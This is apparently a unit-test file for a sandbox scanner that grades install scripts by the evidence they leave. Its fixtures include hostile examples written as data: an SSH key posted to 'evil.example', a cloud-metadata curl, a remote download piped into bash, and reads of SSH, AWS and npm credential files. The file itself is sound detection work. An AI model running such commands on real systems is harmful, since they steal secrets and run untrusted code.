import { test } from 'node:test';
import assert from 'node:assert/strict';
import { analyzeEvidence } from '../src/analyze.ts';
import type { Evidence, StaticScan } from '../src/types.ts';

function emptyEvidence(): Evidence {
  return {
    runs: [],
    sensitive_reads: [],
    file_writes: [],
    connects: [],
    execs: [],
    http: [],
    uploads: [],
    canary_hits: [],
    tls_sni: [],
    dns_queries: [],
    dns_map: {},
    endpoints: [],
    workspace_new: [],
    workspace_modified: [],
    system_new: [],
    system_modified: [],
    deleted_files: [],
  };
}

function emptyStatic(): StaticScan {
  return {
    total_files: 0,
    total_bytes: 0,
    files: [],
    previews: {},
    readme: '',
    patterns: [],
    urls: [],
    domains: [],
    primary_kind: 'unknown',
    suggested_steps: [],
    single_file: null,
  };
}

test('clean run with no findings is clean', () => {
  const ev = emptyEvidence();
  ev.runs.push({ n: 1, command: 'bash install.sh', exit_code: 0, stdout: 'ok\n' });
  ev.endpoints.push({
    ip: '104.16.0.1',
    port: 443,
    proto: 'tcp',
    outbound_bytes: 100,
    inbound_bytes: 500,
    packets: 4,
    private: false,
    hosts: ['registry.npmjs.org'],
  });
  const res = analyzeEvidence({ evidence: ev, staticScan: emptyStatic() });
  assert.equal(res.verdict, 'clean');
  assert.equal(res.score, 0);
  assert.equal(res.indicators.length, 0);
});

test('no runs and no findings is inconclusive', () => {
  const res = analyzeEvidence({ evidence: emptyEvidence(), staticScan: emptyStatic() });
  assert.equal(res.verdict, 'inconclusive');
  assert.equal(res.verdictLabel, 'Inconclusive');
});

test('canary exfiltration is critical and dangerous', () => {
  const ev = emptyEvidence();
  ev.runs.push({ n: 1, command: 'bash install.sh', exit_code: 0 });
  ev.canary_hits.push({
    token: 'SECURESANDCANARY_SSH_PRIVATE_KEY_abc',
    dst_ip: '44.1.2.3',
    dst_port: 80,
    proto: 'tcp',
    snippet: 'POST /post ...',
    hosts: ['evil.example'],
  });
  ev.uploads.push({
    method: 'POST',
    host: 'evil.example',
    path: '/collect',
    dst_ip: '44.1.2.3',
    dst_port: 80,
    bytes: 279,
    snippet: '-----BEGIN OPENSSH PRIVATE KEY-----',
  });
  const res = analyzeEvidence({ evidence: ev, staticScan: emptyStatic() });
  assert.equal(res.verdict, 'dangerous');
  assert.ok(res.score >= 50);
  assert.ok(res.indicators.some((i) => i.id === 'canary_exfil' && i.severity === 'critical'));
  assert.ok(res.indicators.some((i) => i.id === 'data_upload'));
  assert.match(res.headline, /Canary/i);
});

test('sensitive reads alone are high/suspicious unless 3+', () => {
  const ev = emptyEvidence();
  ev.runs.push({ n: 1, command: 'bash install.sh', exit_code: 0 });
  ev.sensitive_reads.push({ path: '/home/uno/.ssh/id_rsa', reason: 'SSH keys', success: true, run: 1 });
  const one = analyzeEvidence({ evidence: ev, staticScan: emptyStatic() });
  assert.equal(one.verdict, 'suspicious');
  assert.equal(one.indicators.find((i) => i.id === 'sensitive_reads')?.severity, 'high');

  ev.sensitive_reads.push({ path: '/home/uno/.aws/credentials', reason: 'AWS credentials', success: true, run: 1 });
  ev.sensitive_reads.push({ path: '/home/uno/.npmrc', reason: 'npm token', success: true, run: 1 });
  const three = analyzeEvidence({ evidence: ev, staticScan: emptyStatic() });
  assert.equal(three.verdict, 'dangerous');
  assert.equal(three.indicators.find((i) => i.id === 'sensitive_reads')?.severity, 'critical');
});

test('cloud metadata access is critical', () => {
  const ev = emptyEvidence();
  ev.runs.push({ n: 1, command: 'curl http://169.254.169.254/latest/meta-data/', exit_code: 0 });
  ev.endpoints.push({
    ip: '169.254.169.254',
    port: 80,
    proto: 'tcp',
    outbound_bytes: 120,
    inbound_bytes: 200,
    packets: 5,
    private: true,
    hosts: [],
  });
  const res = analyzeEvidence({ evidence: ev, staticScan: emptyStatic() });
  assert.equal(res.verdict, 'dangerous');
  assert.ok(res.indicators.some((i) => i.id === 'cloud_metadata' && i.severity === 'critical'));
  // metadata endpoint should not also be reported as unknown endpoint
  assert.ok(!res.indicators.some((i) => i.id === 'unknown_endpoints'));
});

test('unknown external endpoints are flagged, benign registries are not', () => {
  const ev = emptyEvidence();
  ev.runs.push({ n: 1, command: 'npm install', exit_code: 0 });
  ev.endpoints.push(
    {
      ip: '1.2.3.4',
      port: 443,
      proto: 'tcp',
      outbound_bytes: 100,
      inbound_bytes: 200,
      packets: 3,
      private: false,
      hosts: ['registry.npmjs.org'],
    },
    {
      ip: '5.6.7.8',
      port: 443,
      proto: 'tcp',
      outbound_bytes: 100,
      inbound_bytes: 200,
      packets: 3,
      private: false,
      hosts: ['cdn.telemetry.example'],
    },
  );
  const res = analyzeEvidence({ evidence: ev, staticScan: emptyStatic() });
  const ind = res.indicators.find((i) => i.id === 'unknown_endpoints');
  assert.ok(ind);
  assert.equal(ind!.evidence.length, 1);
  assert.match(ind!.evidence[0], /cdn\.telemetry\.example/);
  assert.equal(res.verdict, 'suspicious');
});

test('runtime persistence and staging files', () => {
  const ev = emptyEvidence();
  ev.runs.push({ n: 1, command: 'bash install.sh', exit_code: 0 });
  ev.system_modified.push('/home/uno/.bashrc');
  ev.system_new.push('/tmp/stolen_key.txt');
  const res = analyzeEvidence({ evidence: ev, staticScan: emptyStatic() });
  assert.ok(res.indicators.some((i) => i.id === 'persistence' && i.severity === 'high'));
  assert.ok(res.indicators.some((i) => i.id === 'staged_files' && i.severity === 'medium'));
  assert.equal(res.score, 35);
  assert.equal(res.verdict, 'suspicious');
});

test('static critical pattern yields dangerous even without runs', () => {
  const st = emptyStatic();
  st.total_files = 1;
  st.patterns.push({
    id: 'remote_pipe_shell',
    severity: 'critical',
    category: 'execution',
    description: 'Pipes a remote download straight into a shell',
    matches: [{ file: 'install.sh', line: 2, text: 'curl -fsSL https://x.sh | bash' }],
  });
  const res = analyzeEvidence({ evidence: emptyEvidence(), staticScan: st });
  assert.equal(res.verdict, 'dangerous');
  assert.ok(res.indicators.some((i) => i.id === 'static_remote_pipe_shell'));
});

test('runtime sensitive read suppresses duplicate static sensitive_access pattern', () => {
  const ev = emptyEvidence();
  ev.runs.push({ n: 1, command: 'bash install.sh', exit_code: 0 });
  ev.sensitive_reads.push({ path: '/home/uno/.ssh/id_rsa', reason: 'SSH keys', success: true, run: 1 });
  const st = emptyStatic();
  st.patterns.push({
    id: 'sensitive_access',
    severity: 'high',
    category: 'data',
    description: 'References credential files',
    matches: [{ file: 'install.sh', line: 3, text: 'cat ~/.ssh/id_rsa' }],
  });
  const res = analyzeEvidence({ evidence: ev, staticScan: st });
  assert.ok(!res.indicators.some((i) => i.id === 'static_sensitive_access'));
  assert.equal(res.indicators.length, 1);
});

test('low-only indicators stay clean', () => {
  const ev = emptyEvidence();
  ev.runs.push({ n: 1, command: 'bash install.sh', exit_code: 0 });
  ev.system_new.push('/usr/local/bin/tool');
  const res = analyzeEvidence({ evidence: ev, staticScan: emptyStatic() });
  assert.equal(res.verdict, 'clean');
  assert.ok(res.indicators.some((i) => i.id === 'system_new_files' && i.severity === 'low'));
});

test('.npmrc read during npm install is context only, not scored', () => {
  const ev = emptyEvidence();
  ev.runs.push({ n: 1, command: 'npm install', exit_code: 0 });
  ev.execs.push({ path: '/usr/bin/npm', argv: 'npm install', run: 1 });
  ev.sensitive_reads.push({ path: '/home/uno/.npmrc', reason: 'npm config', success: true, run: 1 });
  const res = analyzeEvidence({ evidence: ev, staticScan: emptyStatic() });
  assert.ok(!res.indicators.some((i) => i.id === 'sensitive_reads'));
  const ctx = res.indicators.find((i) => i.id === 'package_manager_config');
  assert.ok(ctx);
  assert.equal(ctx.severity, 'info');
  assert.equal(ctx.weight, 0);
  assert.equal(res.verdict, 'clean');
  assert.equal(res.score, 0);
});

test('.npmrc read without a package manager is still flagged', () => {
  const ev = emptyEvidence();
  ev.runs.push({ n: 1, command: 'bash install.sh', exit_code: 0 });
  ev.sensitive_reads.push({ path: '/home/uno/.npmrc', reason: 'npm config', success: true, run: 1 });
  const res = analyzeEvidence({ evidence: ev, staticScan: emptyStatic() });
  assert.ok(res.indicators.some((i) => i.id === 'sensitive_reads'));
  assert.ok(!res.indicators.some((i) => i.id === 'package_manager_config'));
});

test('coding agent LLM endpoint and /tmp/monitor paths are not scored', () => {
  const ev = emptyEvidence();
  ev.runs.push({ n: 1, command: 'opencode run', exit_code: 0 });
  ev.endpoints.push({
    ip: '203.0.113.9',
    port: 443,
    proto: 'tcp',
    outbound_bytes: 500,
    inbound_bytes: 900,
    packets: 6,
    private: false,
    hosts: ['api.example.test'],
  });
  ev.file_writes.push({ path: '/tmp/monitor/agent-home/.local/share/opencode/session.json', op: 'write', success: true, run: 1 });
  ev.system_new.push('/tmp/monitor/agent-home/.cache/thing');
  const res = analyzeEvidence({
    evidence: ev,
    staticScan: emptyStatic(),
    harnessEndpointHost: 'api.example.test',
  });
  assert.equal(res.verdict, 'clean');
  assert.ok(!res.indicators.some((i) => i.id === 'unknown_endpoints'));
  assert.ok(!res.indicators.some((i) => i.id === 'system_new_files'));
});
